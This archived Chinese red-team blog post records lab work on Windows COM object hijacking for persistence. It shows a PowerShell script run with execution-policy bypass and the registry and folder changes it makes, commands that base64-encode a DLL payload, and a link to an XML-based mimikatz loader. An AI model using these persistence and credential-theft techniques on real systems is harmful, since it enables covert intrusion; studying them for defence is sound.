---
title: com_xml
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/com-xml.html
published_at: '2018-09-04'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- windows
- ATT&CK
summary: 视频演示： https://github.com/3gstudent/COM-Object-hijacking 不知不觉这条安全道路走快两年了，这博客记录我的学习记录，加油！ payload 加密 1234567891011121314PS
  C:\Users\demon> powershell -ExecutionPo...
license: 版权归原作者所有
content_hash: sha256:fde46168d1bed041f147c83baa37796e9b4a6f58c68e69b44b1233baeb164ba5
---

> **原文标题**：com_xml
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/com-xml.html>
> **发布日期**：2018-09-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 视频演示：

<https://github.com/3gstudent/COM-Object-hijacking>

不知不觉这条安全道路走快两年了，这博客记录我的学习记录，加油！

payload 加密

```stylus
PS C:\Users\demon> powershell -ExecutionPolicy Bypass -File "C:\Users\demon\Desktop\COM Object hijacking persistence.ps1
"
[*] Searching Folder...
[+] Create Folder:  C:\Users\demon\AppData\Roaming\Microsoft\Installer\
[+] Create Folder:  C:\Users\demon\AppData\Roaming\Microsoft\Installer\{BCDE0395-E52F-467C-8E3D-C4579291692E}
[*] Detecting operating system...
[+] OS: x64
[*] Releasing file...
[+] Done.
[*] Modifying registry...
[*] 64-bit:
[*] 32-bit:
[+] Done.
PS C:\Users\demon>
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1536071005118.jpg)

```stylus
PS C:\Users\demon> $fileContent = [System.IO.File]::ReadAllBytes('C:\Users\demon\Desktop\calcmutex.dll')
PS C:\Users\demon> $fileContentEncoded = [System.Convert]::ToBase64String($fileContent)| set-content ("123.txt")
```

<http://www.4hou.com/technology/4958.html>
<https://github.com/3gstudent/test/blob/master/calcmutex.dll>

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1536070047935.jpg)

2.xml_mimikatz
<https://gist.github.com/caseysmithrc/b1190e023cd29c1910c01a164675a22e>

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/089FAE2C918CD0DCAAAD0FA5F201269E.jpg)
